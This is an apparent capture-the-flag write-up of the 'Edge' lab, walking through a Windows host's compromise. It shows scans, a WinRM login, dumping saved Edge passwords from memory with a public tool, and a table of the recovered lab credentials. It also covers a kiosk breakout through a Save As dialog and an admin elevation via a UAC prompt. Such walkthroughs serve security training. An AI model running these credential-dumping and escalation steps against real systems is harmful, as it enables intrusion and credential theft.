# Edge


*Lab link: https://www.hacksmarter.org/courses/9e79d5ba-34f9-4202-a58c-c7bb45491f47

---
# Port scan

## rustscan

```bash
rustscan -a 10.1.186.23 -g -- -Pn                            
10.1.186.23 -> [135,445,3389,5985,49670]
```

## nmap

```bash
sudo nmap -sTCV -Pn -open -T4 10.1.186.23 -p 135,445,3389,5985,49670
[sudo] password for kali: 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-26 10:34 -0500
Stats: 0:00:06 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 0.00% done
Nmap scan report for 10.1.186.23
Host is up (0.17s latency).

PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server
| ssl-cert: Subject: commonName=VantaraOps
| Not valid before: 2026-11-25T15:27:20
|_Not valid after:  2027-05-27T15:27:20
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: VANTARAOPS
|   NetBIOS_Domain_Name: VANTARAOPS
|   NetBIOS_Computer_Name: VANTARAOPS
|   DNS_Domain_Name: VantaraOps
|   DNS_Computer_Name: VantaraOps
|   Product_Version: 10.0.26100
|_  System_Time: 2026-11-26T15:35:07+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49670/tcp open  msrpc         Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=11/26%Time=6B085183%P=x86_64-pc-linux-gnu%r(
SF:TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02/\x08\0\x02
SF:\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-11-26T15:35:08
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -6s, deviation: 0s, median: -6s
```

*note:* Machine seems to be a Windows machine with RPC,SMB,RDP and WinRM ports open.

---
# host resolution

Since we have an open SMB port, we can generate host resolution file using `netexec`.

```bash
$ netexec smb 10.1.186.23 --generate-hosts-file hosts                      
SMB         10.1.186.23     445    VANTARAOPS       [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:True) (SMBv1:None) (Null Auth:True)
                                                                             
$ cat hosts                                                                
10.1.186.23     VANTARAOPS.VantaraOps VANTARAOPS
```

we can add this result to our "/etc/hosts" file.

---
# initial access
## Session validation

We did have a set of provided credential, we can determine which protocol will provide us with remote session by testing with `netexec`.

Only WinRM protocol look like to be able to provide one.

```bash
netexec winrm VANTARAOPS -u jmorris -p 'Fabricat!on2024'              
```

![[Pasted image 20261126105528.png]]
 
 We can validate it with `evil-winrm`.
```bash
evil-winrm -i VANTARAOPS -u jmorris -p 'Fabricat!on2024'
```

And we are in!
![[Pasted image 20261126105653.png]]

## machine enumeration

From enumerating local users, we can see an enormous list of enabled user. This could mean that there is a lot of opportunities or maybe a giant rabbit hole. nonetheless, Its worth mentioning.
![[Pasted image 20261126110037.png]]
![[Pasted image 20261126110308.png]]

We can also conclude that Defender might be enabled. automatic enumeration could be blocked.
Using `Get-Process`, we can see its process runing
![[Pasted image 20261126110806.png]]

Trying to find interesting file in users folder:

![[Pasted image 20261126111325.png]]

We can find a password in an email draft :![[Pasted image 20261126111901.png]]

The lab name is big hint so lets find out if "Edge" is running with `Get-Process`. And it is!
![[Pasted image 20261126161607.png]]

we can determine which version is installed by inspecting its registry key: 
```powershell
reg query "HKCU\SOFTWARE\Microsoft\Edge\BLBeacon" /v version
```

![[Pasted image 20261206160419.png]]

## Edge credential dumping

after searching for vulnerability affecting this version, I found the following article stating that 148 build is affected by a credential dump from process memory flaw.
https://www.bleepingcomputer.com/news/microsoft/microsoft-edge-to-stop-loading-cleartext-passwords-in-memory-on-startup/

The shared PoC in the article hits some access restricting error. https://github.com/L1v1ng0ffTh3L4N/EdgeSavedPasswordsDumper

![[Pasted image 20261206164505.png]]

But I eventually found an other that that worked:
https://github.com/AlexLinov/Edge-Dumper

first we need to make the "exe" on the attack machine:
```bash
x86_64-w64-mingw32-gcc -Wall -O2 edgedump.c -o edgedump.exe -lkernel32
```

Then, we upload it using the remote session and execute it.
![[Pasted image 20261206164844.png]]

It worked! we have some new credentials.

| URL                          | USERNAME | PASSWORD                           |
| ---------------------------- | -------- | ---------------------------------- |
| ops.vantara-industries.local | sburns   | 875&%(#@hjdJFU823kFKh8234          |
| ops.vantara-industries.local | svc_vdi  | V@ntara#Ops1                       |
| microsoft.com                | jmorris  | 1qazxsw2!QAZXSW@                   |
| mail.google.com              | jmorris  | Fabricat!on2025                    |
| teams.microsoft.com          | jmorris  | 1qazxsw2!QAZXSW@                   |
| battle.net                   | jmorris  | JFH823*&%^&21jdsf823&$*sjksa812723 |

---
# Account pivoting

## credential validation

Using previous finding and after a few tries, we can see that "svc_vdi" can have a valid RDP session.
![[Pasted image 20261206210730.png]]

Using `xfreerdp3` we are able to validate that this session is working but it's an RDS session to a kiosk.

```bash
xfreerdp3 /u:svc_vdi /p:<password> /v:10.1.186.23 +clipboard +dynamic-resolution
```

![[Pasted image 20261206170345.png]]

---
# RDS session

## kiosk breakout

We can find an option to export some logs which open a "SaveAS" dialog window.
A way to escape the kiosk session is by typing the full path of `cmd.exe` or `powershell.exe`, in the location bar, in order to get a terminal.

![[Pasted image 20261206195244.png]]

And it worked! we got a session as "svc_vdi".
![[Pasted image 20261206195254.png]]

## Credential discovery

after enumeration our current user directory, we can find a "PuTTY" file configuration in which we can see the credential of user "svc_vdi_mgmt".  
![[Pasted image 20261206195340.png]]

This user is a member of the local administrators group.
![[Pasted image 20261206195441.png]]

we can run as it using `runas.exe`:

```powershell
runas /user:svc_vdi_mgmt cmd
```

![[Pasted image 20261206200755.png]]

but this gave us a limited session.

## privilege escalation
 
In order to get an administrator session we can start a new terminal triggering a UAC prompt:
```powershell
powershell Start-Process cmd.exe -Verb RunAs
```

no password was needed.
![[Pasted image 20261206213338.png]]

And we get an administrator terminal.
![[Pasted image 20261206201418.png]]

---
Happy Hunting!